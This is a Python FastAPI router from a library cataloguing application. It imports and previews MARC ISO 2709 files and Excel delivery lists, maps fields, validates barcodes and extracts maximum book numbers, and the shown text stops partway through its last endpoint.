# -*- coding: utf-8 -*-
"""导入导出：ISO 2709 / 发货清单 Excel / 标准模板导出。"""
from __future__ import annotations

import hashlib
import json
import os
import tempfile
from collections.abc import Iterator
from datetime import datetime, timezone
from contextlib import closing
from pathlib import Path

from fastapi import APIRouter, Depends, File, Form, HTTPException, Query, Request, UploadFile
from pydantic import BaseModel
from sqlalchemy import func, literal, select
from sqlalchemy.orm import Session
from starlette.background import BackgroundTask
from starlette.responses import FileResponse

from ..core import clean as cl
from ..core.marc import MarcWriteError, Record
from ..core.operator import operator_of
from ..core.validators import LEVEL_ERROR, validate
from ..core.config import get_settings
from ..db import get_db
from ..models import CallNoCounter, HoldingORM, RecordORM
from ..io.excel import (missing_required, read_delivery_with_meta, row_to_draft_record)
from ..io.iso import parse_response_fields, read_iso
from ..core.route_meta import api

router = APIRouter(prefix="/import", tags=["import-export"])

#: 按文件类型设大小上限（字节）。ISO 为定长记录文本，可较大；xlsx 是压缩包，
#: 解析压力在解压与行遍历，上限收小一些。超限返回 413，提示分批导入。
def _upload_limits() -> dict[str, int]:
    """按文件类型的大小上限（字节），真源在 core/config.py。"""
    settings = get_settings()
    return {
        "iso": settings.upload_limit_iso_bytes,
        "xlsx": settings.upload_limit_xlsx_bytes,
    }


_UPLOAD_LIMITS = _upload_limits()
#: 兼容既有引用：默认上限取 ISO 档。
MAX_UPLOAD_BYTES = _UPLOAD_LIMITS["iso"]

_CHUNK_SIZE = 1024 * 1024

#: 导出编码白名单：未校验时传任意串会在 record_to_iso 抛 500（应在边界拦成 400）。
_ALLOWED_ENCODINGS = {"gbk", "gb18030", "gb2312", "utf-8", "utf8"}


def _encoding_or_400(encoding: str | None) -> str:
    enc = (encoding or "").lower()
    if enc not in _ALLOWED_ENCODINGS:
        raise HTTPException(400, f"不支持的导出编码：{encoding!r}（可选 GBK / GB18030 / UTF-8）")
    return enc


# --------------------------------------------------------------------------
# 预览解析缓存：翻页重传同一文件不再重复解析（数据库表 + 按操作人隔离）

def _preview_cache_max_bytes() -> int:
    """缓存总量上限（字节）：真源在 core/config.py，可经 JIANJI_PREVIEW_CACHE_BYTES 调整。"""
    return get_settings().preview_cache_bytes


#: 兼容旧引用：条目数上限取默认配置。
_PREVIEW_CACHE_MAX_ENTRIES = 64


def _preview_cache_key(data: bytes, operator: str | None) -> str:
    """缓存键 = 操作人 + 文件内容摘要（不同操作人不串缓存）。"""
    h = hashlib.sha256()
    h.update((operator or "").encode("utf-8"))
    h.update(b"\0")
    h.update(data)
    return h.hexdigest()


def _preview_cache_load(db: Session, key: str):
    """按缓存键读解析结果；命中即刷新 accessed_at（LRU 淘汰依据）。

    缓存只是加速手段：读取/解码失败一律按未命中处理，不让预览失败。
    """
    from ..models import PreviewCache
    row = db.get(PreviewCache, key)
    if row is None:
        return None
    try:
        payload = row.payload or {}
        records = []
        for item in payload["records"]:
            rec = Record.from_json(item["fields"])
            rec.leader = item["leader"]
            records.append(rec)
        parse_errors = payload.get("parse_errors", [])
    except (ValueError, KeyError, TypeError):
        return None
    try:
        row.accessed_at = datetime.now(timezone.utc)
        db.commit()
    except Exception:                       # noqa: BLE001 - 刷新时间失败不影响预览
        db.rollback()
    return records, parse_errors


def _evict_preview_cache(db: Session, *, keep_key: str | None = None) -> None:
    """按 accessed_at 最旧优先淘汰，守住体积与条目上限（跨实例共享同一张表）。"""
    from ..models import PreviewCache
    rows = (db.query(PreviewCache.key, PreviewCache.byte_size)
            .order_by(PreviewCache.accessed_at.asc().nullsfirst(),
                      PreviewCache.created_at.asc())
            .all())
    total = sum(int(b or 0) for _, b in rows)
    count = len(rows)
    max_bytes = _preview_cache_max_bytes()
    for key, size in rows:
        if total <= max_bytes and count <= _PREVIEW_CACHE_MAX_ENTRIES:
            break
        if key == keep_key:
            continue
        db.query(PreviewCache).filter(PreviewCache.key == key).delete(synchronize_session=False)
        total -= int(size or 0)
        count -= 1


def _preview_cache_store(db: Session, key: str, records: list[Record], parse_errors: list,
                         operator: str | None = None) -> None:
    """写入/刷新缓存条目并淘汰超额旧条目；任何异常只回滚缓存写，不影响预览主流程。"""
    from ..models import PreviewCache
    payload = {"records": [{"leader": r.leader, "fields": r.to_json()} for r in records],
               "parse_errors": parse_errors}
    size = len(json.dumps(payload, ensure_ascii=False).encode("utf-8"))
    now = datetime.now(timezone.utc)
    try:
        row = db.get(PreviewCache, key)
        if row is None:
            db.add(PreviewCache(key=key, operator=operator, payload=payload,
                                byte_size=size, accessed_at=now, created_at=now))
        else:
            row.payload = payload
            row.byte_size = size
            row.accessed_at = now
        db.flush()
        _evict_preview_cache(db, keep_key=key)
        db.commit()
    except Exception:                       # noqa: BLE001 - 缓存写失败不阻断预览
        db.rollback()


def limit_for(kind: str) -> int:
    """按文件类型取大小上限；未知类型退回 ISO 默认档。"""
    return _UPLOAD_LIMITS.get(kind, MAX_UPLOAD_BYTES)


def read_upload(file: UploadFile, kind: str = "iso") -> bytes:
    """读上传文件，超上限直接 413（预览/小文件路径共用入口）。

    后台批量导入请走 `save_upload_to_temp()`：分片落盘，不把整块文件读进内存。
    """
    limit = limit_for(kind)
    data = file.file.read(limit + 1)
    if len(data) > limit:
        raise HTTPException(
            413, f"文件超过大小上限（{limit // (1024 * 1024)} MB），请分批导入")
    if not data:
        raise HTTPException(400, "文件是空的")
    return data


def save_upload_to_temp(file: UploadFile, kind: str, dest_dir: str | Path,
                        target_name: str | None = None) -> Path:
    """分片落盘上传文件，不把整块读进内存；超上限直接 413。

    - 每次只读 1 MB 分片写盘，请求内存里不留全量副本；
    - 超限立即中断并删掉已写的半截文件；
    - `target_name` 指定落盘文件名（后台任务用 `<job_id>.bin` 便于清理）；
    返回落盘路径。
    """
    from uuid import uuid4

    limit = limit_for(kind)
    dest = Path(dest_dir)
    dest.mkdir(parents=True, exist_ok=True)
    path = dest / (target_name or f"upload-{uuid4().hex}")
    size = 0
    handle = open(path, "wb")
    try:
        while True:
            chunk = file.file.read(_CHUNK_SIZE)
            if not chunk:
                break
            size += len(chunk)
            if size > limit:
                raise HTTPException(
                    413, f"文件超过{kind}上限（{limit // (1024 * 1024)} MB），请分批导入")
            handle.write(chunk)
        if size == 0:
            raise HTTPException(400, "文件是空的")
        if kind == "xlsx":
            handle.flush()
            with open(path, "rb") as probe:
                if probe.read(4) != b"PK\x03\x04":
                    raise HTTPException(
                        400, "不是有效的 .xlsx 文件（内容损坏或格式不符）")
    except BaseException:
        handle.close()
        path.unlink(missing_ok=True)
        raise
    handle.close()
    return path


def _save_records(db: Session, records: list[Record], source: str,
                  library_id: int | None = None,
                  barcode_start: str | None = None, force: bool = False) -> dict:
    from ..services.batch import import_records_to_db
    return import_records_to_db(db, records, source, library_id=library_id,
                                barcode_start=barcode_start, force=force)


def _barcode_start_or_400(start: str) -> str | None:
    """校验条码起始号（前缀 + 数字）；非法 → 400（不要让它到写库时才炸）。"""
    s = (start or "").strip()
    if not s:
        return None
    from ..services.batch import make_barcode_allocator
    try:
        make_barcode_allocator(s)
    except ValueError as e:
        raise HTTPException(400, str(e))
    return s


def _record_barcode(rec) -> str:
    """记录自带的第一个条码。口径与 `services/batch.py::_record_barcodes` 一致：
    **逐字段**先 `$h`（旧布局）再 `$b`（新布局），没有才看 995。

    逐字段而不是"整条记录二选一"：混合布局的文件里两种写法的 905 可以并存
    （已修正）。
    """
    for f in rec.get_fields("905"):
        v = (f.get("h") or f.get("b") or "").strip()
        if v:
            return v
    for f in rec.get_fields("995"):
        for code in ("f", "h", "a"):
            v = (f.get(code) or "").strip()
            if v:
                return v
    return ""


def _preview_verdicts(records, class_rule):
    """**预演**：按导入时同一套流程逐条判定，回答"导进去会发生什么"。

    为什么要在导入之前跑一遍：实际导入文件中可能有一部分记录会被质检拦下
    （如尺寸、年份填写不规范），用户导完才发现，只能回头逐条处理。
    预演把这件事提前到点击导入之前。

    必须复刻导入端的顺序 —— **清洗 → 截短分类号 → 质检 → 条码**：
    只跑 `validate()` 不跑清洗，会把 `606$a` 重复这类"清洗后自动消失"的问题
    也算成错误，结论可能完全相反。

    一次算两套口径，前端切换「资源库 / 图书库」时不必重新上传：
      - 图书库：质检错误或没有条码 → 跳过；
      - 资源库：原样入库（按 ISBN 去重），只统计"没有 ISBN"的条数，不拦。
    """
    from ..core import clean as cl
    from ..services.batch import shorten_record_class_nos

    issues = []
    reasons = {}
    skip_catalog = 0
    no_isbn = 0

    def bump(key, label):
        item = reasons.setdefault(key, {"key": key, "label": label, "count": 0})
        item["count"] += 1

    for rec in records:
        cl.clean_record(rec, migrate_pinyin=True)
        shorten_record_class_nos(rec, class_rule)
        row_issues = []
        for f in validate(rec):
            if f.level != LEVEL_ERROR:
                continue
            row_issues.append(f.message)
            bump(f.rule_id or f.message, f.rule_name or f.message)
        if not row_issues and not _record_barcode(rec):
            row_issues.append("缺少条码")
            bump("no_barcode", "缺少条码")
        if row_issues:
            skip_catalog += 1
        if not (rec.first_value("010", "a") or "").strip():
            no_isbn += 1
        issues.append(row_issues)

    total = len(records)
    verdicts = {
        "records": {
            "target": "records", "total": total,
            "will_import": total - skip_catalog, "will_skip": skip_catalog,
            "reasons": sorted(reasons.values(), key=lambda x: -x["count"]),
        },
        "resource": {
            "target": "resource", "total": total,
            "will_import": total, "will_skip": 0, "no_isbn": no_isbn,
            "reasons": ([{"key": "no_isbn",
                          "label": "没有 ISBN（仍会入库，但不参与去重）",
                          "count": no_isbn}] if no_isbn else []),
        },
    }
    return verdicts, issues


@router.post("/iso/preview")
@api(module="io", level="read")
def preview_iso(request: Request, file: UploadFile = File(...), limit: int = 10,
                page: int = 1, mapping: str = "", db: Session = Depends(get_db)):
    """**只解析、不落库**：条数、解析错误、逐条 MARC 字段、字段统计，外加**预演结论**。

    供导入界面「先看一眼再决定导到哪 / 要不要映射字段」用：

    - `records[].rows`：当前页记录的字段，**一行一个字段**（子字段同行横排）；
    - `records[].issues`：这条会被拦下的原因（空数组 = 能进）；
    - `verdicts.records` / `verdicts.resource`：两套落点各自的「将入库 / 将跳过」；
    - `field_stats`：全文件出现过的 `tag$code` 及次数，做字段映射的依据；
    - `suggested_mapping`：兼容字段表的自动关联建议（源 → 目标）。

    `mapping`（JSON 字符串，同导入接口）**必须参与预演**：不套映射时，书商文件
    （条码在 909）会被算成"全部缺条码"，结论完全反过来。不传则用系统建议。
    """
    from ..io.iso import (compat_field_options, iso_field_stats, parse_response_fields,
                          record_rows_json, suggest_mapping, target_field_options)
    from ..services.settings import class_no_rule

    data = read_upload(file)
    # 翻页重传同一文件时复用解析缓存（按操作人隔离、有界淘汰），不再每次重解析
    # 最高 256MB 的 ISO。
    cache_key = _preview_cache_key(data, operator_of(request))
    cached = _preview_cache_load(db, cache_key)
    if cached is not None:
        records, parse_errors = cached
    else:
        records, parse_errors = read_iso(data)
        _preview_cache_store(db, cache_key, records, parse_errors, operator_of(request))
    if not records:
        raise HTTPException(400, "未解析到任何记录：" + str(parse_errors[:3]))

    stats = iso_field_stats(records)
    # `notes`：文件里有、但没被自动关联的源字段及**原因**。
    # "905 已经齐全"的文件会一条建议都没有，不解释的话用户以为功能坏了。
    mapping_notes: dict[str, str] = {}
    sug = suggest_mapping([s["key"] for s in stats], mapping_notes)
    target_keys = {t["key"] for t in target_field_options()}
    for s in stats:
        # 每个字段自带两种"已经对上"的信息，界面直接照着显示，不用自己推：
        #   - `known`：本来就是我们认得的字段（如 010$a / 210$d）→ 同名对应，无需映射
        #   - `suggested`：兼容字段的自动关联（如 909$a → 905$b）
        s["known"] = s["key"] in target_keys
        s["suggested"] = sug.get(s["key"], "")

    page_size = max(1, min(int(limit or 10), 50))
    page = max(1, int(page or 1))
    start = (page - 1) * page_size
    chunk = records[start:start + page_size]

    # 先把当前页的 MARC 字段拍下来（**映射之前**）。
    # 用户展开一行是想看"这个文件里到底有什么"，套完映射再显示，909 会凭空
    # 多出一条 905，看着像文件里本来就有 —— 那是两回事。摘要与预演才走映射。
    raw_rows = [record_rows_json(rec) for rec in chunk]

    fmap = _field_mapping_or_400(mapping) if (mapping or "").strip() else sug
    if fmap:
        # 注意用 `_apply_mapping_to_all`：`apply_field_mapping` 是**单条记录**的函数
        _apply_mapping_to_all(records, fmap)

    verdicts, issues = _preview_verdicts(records, class_no_rule(db))

    def brief(rec):
        return {
            "title": rec.first_value("200", "a") or "",
            "isbn": rec.first_value("010", "a") or "",
            "class_no": rec.first_value("690", "a") or "",
            "publisher": rec.first_value("210", "c") or "",
            "year": rec.first_value("210", "d") or "",
            "barcode": _record_barcode(rec),
        }

    with_barcode = sum(1 for r in records if _record_barcode(r))
    with_class = sum(1 for r in records if (r.first_value("690", "a") or "").strip())
    return {"total": len(records), **parse_response_fields(records, parse_errors),
            "with_barcode": with_barcode, "with_class_no": with_class,
            "page": page, "page_size": page_size,
            "applied_mapping": fmap or {},
            "verdicts": verdicts,
            # 兼容旧字段：`sample` 仍是"当前页的著录摘要"
            "sample": [brief(r) for r in chunk],
            # 逐条字段：**一行一个 MARC 字段**、子字段同行横排
            "records": [{"index": start + i + 1, **brief(r), "issues": issues[start + i],
                         "rows": raw_rows[i]}
                        for i, r in enumerate(chunk)],
            "field_stats": stats,
            "suggested_mapping": sug,
            "mapping_notes": mapping_notes,
            "target_fields": target_field_options(),
            "compat_fields": compat_field_options()}


def _field_mapping_or_400(raw: str | None) -> dict | None:
    """解析 ISO 字段映射（JSON 字符串 `{"源 tag$code": "目标 tag$code"}`）；非法 → 400。"""
    if not (raw or "").strip():
        return None
    try:
        mp = json.loads(raw)
        if not isinstance(mp, dict):
            raise ValueError
    except Exception:
        raise HTTPException(400, "mapping 必须是 JSON 对象（源 tag$code -> 目标 tag$code）")
    from ..io.iso import parse_tag_code
    out: dict[str, str] = {}
    for k, v in mp.items():
        if not isinstance(k, str) or parse_tag_code(k) is None:
            raise HTTPException(400, f"映射源字段格式非法：{k!r}（应为 `tag$code`，如 909$b）")
        if not isinstance(v, str) or parse_tag_code(v) is None:
            raise HTTPException(400, f"映射目标字段格式非法：{v!r}（应为 `tag$code`，如 905$b）")
        out[k] = v
    return out


@router.post("/iso")
@api(module="io")
def import_iso(file: UploadFile = File(...), source: str = "import",
               target: str = "resource", library_id: int | None = None,
               barcode_start: str = "",
               force: bool = False, mapping: str = "",
               new_library_name: str | None = Query(None, max_length=64),
               barcode_digits: str | None = Query(None, max_length=200),
               db: Session = Depends(get_db)):
    """导入 ISO 2709（同步；大文件请走 `POST /jobs/import-iso`）。

    `target` 决定落点（与发货清单路径同一口径）：
      - `resource`（默认）：写入套录资源库 —— 图书库只存编目校验好的记录；
        按 ISBN upsert 去重，`library_id` = **资源库** id（缺省「手工导入」）。
      - `records`：写入图书库 —— 每条都要有条码（记录自带 `905`/`995`，或由
        `barcode_start`〔前缀 + 数字，如 `A00000001`〕生成），缺条码的不入库；
        `library_id` = **图书库** id（缺省默认图书库）。`force=true` 放行质检 ERROR。

    `mapping`：**字段映射**（JSON 字符串，`{"源 tag$code": "目标 tag$code"}`，
    见 `/import/iso/preview` 的 `field_stats`）。用它把书商数据里我们不认的字段
    搬到我们的字段上，例如 `{"909$b": "905$f"}`。

    `new_library_name` / `barcode_digits`（仅 `target=records`）：导入时可直接
    新建图书库并/或快捷设置该库允许的条码位数（JSON 数组或逗号分隔）。

    传了却不存在的 id 一律 **404**，不再静默落到默认库。
    """
    if target not in ("resource", "records"):
        raise HTTPException(400, "target 必须是 resource/records")

    new_lib_name = (new_library_name or "").strip()
    if new_lib_name and target != "records":
        raise HTTPException(400, "只有导入图书库时才能新建图书库")
    # 先校验/落点再解析/写库：坏 id、新库重名或位数非法应当在动手之前报错。
    created_lib_id: int | None = None
    if target == "records":
        from ..services.book_libraries import apply_import_library
        try:
            lib = apply_import_library(db, library_id, new_lib_name, barcode_digits)
        except ValueError as e:
            db.rollback()
            msg = str(e)
            raise HTTPException(409 if "同名" in msg else 404 if "不存在" in msg else 400, msg)
        library_id = lib.id
        if new_lib_name:
            created_lib_id = lib.id
    start = _barcode_start_or_400(barcode_start)
    fmap = _field_mapping_or_400(mapping)

    data = read_upload(file)
    records, parse_errors = read_iso(data)
    if not records:
        raise HTTPException(400, f"未解析到任何记录：{parse_errors[:3]}")

    mapped = _apply_mapping_to_all(records, fmap)
    # 解析错误**随结果一起回**：明细可截，计数/部分成功标志不可省。
    # 旧实现只回前 10 条且没有计数，坏掉的几十条静默消失。
    parse_fields = parse_response_fields(records, parse_errors)

    if target == "resource":
        from ..services.resource_cache import import_iso_records_to_library
        try:
            result = import_iso_records_to_library(db, records, library_id, source_tag=source)
        except ValueError as e:                  # 资源库不存在
            raise HTTPException(404, str(e))
        db.commit()
        result.update(parse_fields)
        if mapped:
            result["mapped"] = mapped
        return result

    result = _save_records(db, records, source=source, library_id=library_id,
                           barcode_start=start, force=force)
    if created_lib_id and result.get("imported", 0) == 0:
        from ..services.book_libraries import discard_new_library
        if discard_new_library(db, created_lib_id):
            db.commit()
            result["library_discarded"] = True
            result["library_id"] = None
    result["target"] = "records"
    result.update(parse_fields)
    if mapped:
        result["mapped"] = mapped
    return result


def _apply_mapping_to_all(records: list[Record], fmap: dict | None) -> list[str]:
    """把字段映射套到整批记录上；返回**整批合计**的动作描述（文件级，不是逐条）。

    ⚠️ 用 `tally` 累加，**不要**去重收集逐条消息 —— 那样同一条消息被并成一条，
    而里面的数字是**首条记录**的，看起来像总数（实测导 150 册显示"9 处"，真值 450）。
    """
    if not fmap:
        return []
    from ..io.iso import apply_field_mapping, format_mapping_totals
    tally: dict = {}
    for rec in records:
        apply_field_mapping(rec, fmap, tally=tally)
    return format_mapping_totals(tally)


def _with_temp_xlsx(data: bytes, fn):
    """把上传的 xlsx 落到临时文件、交给 fn(path)、用完即删（Excel 解析的唯一落盘入口）。

    `fn` 抛 `ValueError`（如 `_load_rows` 的行数上限，见 io/excel.py）统一转 400：
    上限错误是**用户的输入问题**，不该以 500 形式暴露。
    """
    from ..io.excel import validate_xlsx_bytes
    try:
        validate_xlsx_bytes(data)
    except ValueError as exc:
        raise HTTPException(400, str(exc)) from exc
    import os
    import tempfile
    fd, tmp_path = tempfile.mkstemp(suffix=".xlsx")
    with os.fdopen(fd, "wb") as f:
        f.write(data)
    try:
        return fn(tmp_path)
    except ValueError as e:
        raise HTTPException(400, str(e)) from e
    finally:
        os.unlink(tmp_path)


@router.post("/delivery-inspect")
@api(module="io", level="read")
def inspect_delivery_excel(file: UploadFile = File(...),
                           sheet: str | None = None, header_row: int | None = None):
    """读取发货清单的**表结构**（工作表 / 表头行 / 各列 + 自动识别的映射），
    供前端「手动选择映射」界面用。**不写库、不构造记录**。

    可传 `sheet` / `header_row` 反复预览（用户在界面上换表或改表头行时重取）。
    """
    from ..io.excel import inspect_delivery
    return _with_temp_xlsx(
        read_upload(file, kind="xlsx"),
        lambda p: inspect_delivery(p, sheet=sheet, header_row=header_row))


def _import_delivery_to_resource(db: Session, rows, library_id: int | None, *,
                                 progress_cb=None, cancel_cb=None) -> dict:
    """发货清单 → **资源库草稿**（原有行为；不强制任何字段）。

    可选 `cancel_cb` / `progress_cb(done, total, snapshot)` 供后台任务使用：
    每 200 行（以及每个分块前）检查取消，传了回调则分块提交并报进度。
    """
    from ..models import ResourceLibrary, ResourceRecordORM
    from ..services import compute_search_columns
    from ..services.resource_cache import _iso_bytes, upsert_resource_record

    if library_id:
        lib = db.get(ResourceLibrary, library_id)
        if lib is None:
            raise HTTPException(404, f"资源库不存在：{library_id}")
    else:
        query = db.query(ResourceLibrary).filter(ResourceLibrary.name == "发货清单草稿")
        if progress_cb is not None or cancel_cb is not None:
            query = query.with_for_update()      # 并发后台任务不重复建同名草稿库
        lib = query.first()
        if lib is None:
            lib = ResourceLibrary(name="发货清单草稿", origin="发货清单生成的原始编目底稿")
            db.add(lib)
            db.flush()
        if progress_cb is not None or cancel_cb is not None:
            db.commit()                          # 让其他任务立刻看到这个库

    def snapshot() -> dict:
        return {"target": "resource", "library": lib.name, "library_id": lib.id,
                "imported": added, "updated": updated, "skipped": skipped,
                "errors": [], "error_count": 0}

    added = updated = skipped = 0
    total = len(rows)
    chunk = 200
    for i, r in enumerate(rows, 1):
        if cancel_cb is not None and (i - 1) % chunk == 0:
            cancel_cb()
        if r.is_summary_row or not r.title:
            skipped += 1
        else:
            # 每行一个 SAVEPOINT：单行失败不残留半成品，也不撤销前面已成功的行。
            with db.begin_nested():
                rec = row_to_draft_record(r)
                action = upsert_resource_record(db, rec, lib.id, source_tag="发货清单")
                if action == "inserted":
                    added += 1
                elif action == "updated":
                    updated += 1
                else:                       # 无 ISBN 的草稿仍入库
                    cl.clean_record(rec, migrate_pinyin=True)
                    cols = compute_search_columns(rec)
                    db.add(ResourceRecordORM(library_id=lib.id, marc_raw=_iso_bytes(rec),
                                             leader=rec.leader,
                                             fields=json.loads(rec.to_json()),
                                             source_tag="发货清单", **cols))
                    added += 1
        if progress_cb is not None and i % chunk == 0:
            db.commit() if (progress_cb is not None or cancel_cb is not None) else None
            progress_cb(i, total, snapshot())
    lib.record_count = (db.query(ResourceRecordORM)
                        .filter(ResourceRecordORM.library_id == lib.id).count())
    db.commit()
    result = snapshot()
    result["record_count"] = lib.record_count
    return result


def _import_delivery_to_records(db: Session, rows, library_id: int | None,
                                force: bool) -> dict:
    """发货清单 → **图书库**（直接入库）。

    与"资源库草稿"的关键差别：
      - **强制字段**按行校验（`missing_required()`：条码号 + 索书号〔分类号+书次号〕+
        正题名 + 出版者 + 出版年），缺任一项该行**不入库**、进 `errors`；
      - 行内建记录 + 建馆藏（条码、索书号、905 一并生成，走 `create_holdings` 同一套规则）；
      - 质检 ERROR 的行默认**拒绝**（`force=true` 才放行）—— 图书库只收校验好的记录。
    批量写入的实现在 `services.delivery_import`：按块批量 INSERT，失败回退逐行隔离。
    """
    from ..services.delivery_import import import_delivery_rows_to_records
    from .book_libraries import resolve_library

    lib = resolve_library(db, library_id)      # 图书库不存在 → 404（不静默落默认库）
    # 操作日志汇总由 service 内部随事务入 outbox（Core 批量 INSERT 绕过 ORM 事件），
    # 这里不再重复记一行。
    return import_delivery_rows_to_records(db, rows, lib, force)


@router.post("/delivery-excel")
@api(module="io")
def import_delivery_excel(file: UploadFile = File(...), create: bool = False,
                          target: str = "resource", library_id: int | None = None,
                          force: bool = False,
                          sheet: str | None = None, header_row: int | None = None,
                          mapping: str | None = None,
                          new_library_name: str | None = Query(None, max_length=64),
                          barcode_digits: str | None = Query(None, max_length=200),
                          db: Session = Depends(get_db)):
    """导入发货清单：预览清洗结果；create=true 时按 `target` 落库。

    - `target=resource`（默认）：草稿写入**资源库**（图书库只存编目校验好的记录）；
    - `target=records`：**直接进图书库** —— 每行必须满足强制字段（条码号 + 索书号
      〔分类号+书次号〕+ 正题名 + 出版者 + 出版年），并逐行建馆藏；质检 ERROR 的行
      默认拒绝（`force=true` 放行）。
    - `sheet` / `header_row`：指定工作表与表头行（不给 → 自动：选匹配列名最多的一行）；
    - `mapping`：**手动列映射**（JSON 字符串，`{"列下标": "字段key"}`，见 `/delivery-inspect`），
      给了就以它为准；不在注册表的字段值该列不导入。
    - `library_id`：**含义随 target 变** —— `resource` 时是资源库 id（缺省「发货清单草稿」），
      `records` 时是**图书库** id（缺省默认图书库）。传了不存在的 id → 404。
    - `new_library_name` / `barcode_digits`（仅 `target=records` 且 `create=true`）：
      可在导入时直接新建图书库，并/或快捷设置该库允许的条码位数（JSON 数组或逗号分隔）。
    """
    if target not in ("resource", "records"):
        raise HTTPException(400, "target 必须是 resource/records")

    mp = None
    if mapping:
        try:
            mp = json.loads(mapping)
            if not isinstance(mp, dict):
                raise ValueError
        except Exception:
            raise HTTPException(400, "mapping 必须是 JSON 对象（列下标 -> 字段名）")

    new_lib_name = (new_library_name or "").strip()
    if new_lib_name and target != "records":
        raise HTTPException(400, "只有导入图书库时才能新建图书库")

    # 目标库先校验/创建再解析文件：坏 id、新库重名或位数非法应当在动手之前报错。
    # 新建库/改位数只随创建导入生效（预览不改库）；若后续解析失败未提交，会话关闭回滚。
    created_lib_id: int | None = None
    if create and target == "records":
        from ..services.book_libraries import apply_import_library
        try:
            lib = apply_import_library(db, library_id, new_lib_name, barcode_digits)
        except ValueError as e:
            db.rollback()
            msg = str(e)
            raise HTTPException(409 if "同名" in msg else 404 if "不存在" in msg else 400, msg)
        library_id = lib.id
        if new_lib_name:
            created_lib_id = lib.id

    rows, meta = _with_temp_xlsx(
        read_upload(file, kind="xlsx"),
        lambda p: read_delivery_with_meta(p, sheet=sheet, header_row=header_row, mapping=mp))

    def row_json(r):
        return {"seq": r.seq, "isbn": r.isbn, "title": r.title, "subtitle": r.subtitle,
                "series": r.series, "publisher": r.publisher, "authors": r.authors,
                "role": r.role, "year": r.year, "cls_coarse": r.cls_coarse,
                "price": r.price, "qty": r.qty, "package": r.package,
                "class_no": r.class_no, "book_no": r.book_no, "volume": r.volume,
                "call_no": r.call_no, "barcode": r.barcode,
                "missing_required": missing_required(r),
                "warnings": r.warnings, "is_summary": r.is_summary_row}

    out = {"rows": [row_json(r) for r in rows[:100]],
           "rows_total": len(rows),
           # 本次**实际读了哪张表、读了多少行**（回应用户"几千行只进了 1000 条"）
           "sheet": meta["sheet"], "sheets": meta["sheets"],
           "sheets_info": meta["sheets_info"], "read_rows": meta["data_rows"],
           "summary": {"total": len(rows),
                       "summary_rows": sum(1 for r in rows if r.is_summary_row),
                       "with_warnings": sum(1 for r in rows if r.warnings),
                       # 逐条告警汇总清单（前端可直接展示"哪里不对"）
                       "warnings": [w for r in rows for w in r.warnings]}}
    if create:
        if target == "records":
            out["created"] = _import_delivery_to_records(db, rows, library_id, force)
            if created_lib_id and out["created"].get("imported", 0) == 0:
                from ..services.book_libraries import discard_new_library
                if discard_new_library(db, created_lib_id):
                    db.commit()
                    out["created"]["library_discarded"] = True
                    out["created"]["library_id"] = None
        else:
            out["created"] = _import_delivery_to_resource(db, rows, library_id)
    return out


# --------------------------------------------------------------------------
#  反向提取最大书次号（对标参考系统「提取清单最大号」，纯逻辑见 services/book_no_extract.py）
# --------------------------------------------------------------------------

class BookNoExtractIn(BaseModel):
    library_id: int
    text: str = ""
    dry_run: bool = True


def _book_no_extract_result(db: Session, library_id: int, lines: list[str],
                            dry_run: bool, meta: dict | None = None) -> dict:
    """提取 + （可选）抬号。JSON 入口与文件入口**共用这一份**，口径不会分叉。

    `dry_run=True` 时只算不写（前端先预览"哪个分类号会被抬到几"，确认了再落）。
    抬号只升不降：`_raise_seq` 用的是 `GREATEST(current, target)`，
    所以重复点、或者计数器本来就更高，都不会把号改小（改小会撞上已发出的号）。
    """
    from .book_libraries import resolve_library
    from ..core import oplog
    from ..services.batch import _raise_seq
    from ..services.book_no_extract import extract_max_book_no

    lib = resolve_library(db, library_id)
    rep = extract_max_book_no(lines)
    for it in rep["items"]:
        key = f"lib{lib.id}|{it['class_no']}"
        row = db.get(CallNoCounter, key)
        it["current"] = row.current_seq if row is not None else 0
        it["raised"] = it["max_no"] > it["current"]
    applied = [it for it in rep["items"] if it["raised"]]
    if not dry_run:
        for it in applied:
            _raise_seq(db, f"lib{lib.id}|{it['class_no']}", it["max_no"])
        db.commit()
        if applied:
            # 这是"改计数器"不是"改记录"，故记 ACTION_SETTINGS（见 core/oplog.py）。
            # 用 clear_entries()（原地清空）而非 discard+begin：本函数在路由的
            # 子 context 里跑，换绑对象父 context 看不到（见 core/oplog.begin 的说明）。
            oplog.clear_entries()
            oplog.append_bulk(
                oplog.ACTION_SETTINGS, library_id=lib.id, count=len(applied),
                note=f"提取最大书次号：抬高 {len(applied)} 个分类号的计数器"
                     f"（最高 {max(i['max_no'] for i in applied)}）")
    out = {"library_id": lib.id, "library": lib.name,
           "dry_run": bool(dry_run), "applied": len(applied), **rep}
    if meta:
        out["sheet"] = meta.get("sheet")
        out["sheets"] = meta.get("sheets")
        out["read_rows"] = meta.get("data_rows")
    return out


@router.post("/book-no-extract")
@api(module="io")
def book_no_extract(payload: BookNoExtractIn, db: Session = Depends(get_db)):
    """从**粘贴的索书号列表**反向提取最大书次号（`dry_run=true` 只预览、不落库）。"""
    from ..services.book_no_extract import lines_from_text
    lines = lines_from_text(payload.text)
    if not lines:
        raise HTTPException(400, "没有读到任何索书号：请每行一个，或从 Excel 整列复制粘贴")
    return _book_no_extract_result(db, payload.library_id, lines, payload.dry_run)


@router.post("/book-no-extract-file")
@api(module="io")
def book_no_extract_file(file: UploadFile = File(...),
                         library_id: int = Form(...),
                         dry_run: bool = Form(True),
                         sheet: str | None = Form(None),
                         db: Session = Depends(get_db)):
    """从**上传的清单**（.xlsx / .csv / .txt）反向提取最大书次号。

    Excel 只吃**索书号那一列**：表头命名为「索书号」即自动识别
    （`io/excel.py::DELIVERY_COLUMNS`），其余列原样忽略 ——
    **不要求"清单只留一列、列名必须叫索书号、中间不能有空行"**（参考系统那套约定我们不学，
    列名对不上时给的是"表头长什么样"的明确提示 + 粘贴框兜底，而不是静默处理 0 行）。
    `.csv` / `.txt` 按「每行一个索书号」读（逗号/分号分隔也认）。
    """
    from ..io.excel import inspect_delivery, read_delivery_with_meta
    from ..services.book_no_extract import lines_from_text

    name = (file.filename or "").lower()
    data = read_upload(file, kind="xlsx")
    if name.endswith((".csv", ".txt")):
        text = None
        for enc in ("utf-8-sig", "gb18030"):
            try:
                text = data.decode(enc)
                break
            except UnicodeDecodeError:
                continue
        if text is None:
            raise HTTPException(400, "无法识别文本编码（支持 UTF-8 / GBK）")
        lines = lines_from_text(text)
        if not lines:
            raise HTTPException(400, "文件里没有读到任何内容")
        return _book_no_extract_result(db, library_id, lines, dry_run)

    from ..io.excel import validate_xlsx_bytes
    try:
        validate_xlsx_bytes(data)
    except ValueError as exc:
        raise HTTPException(400, str(exc)) from exc
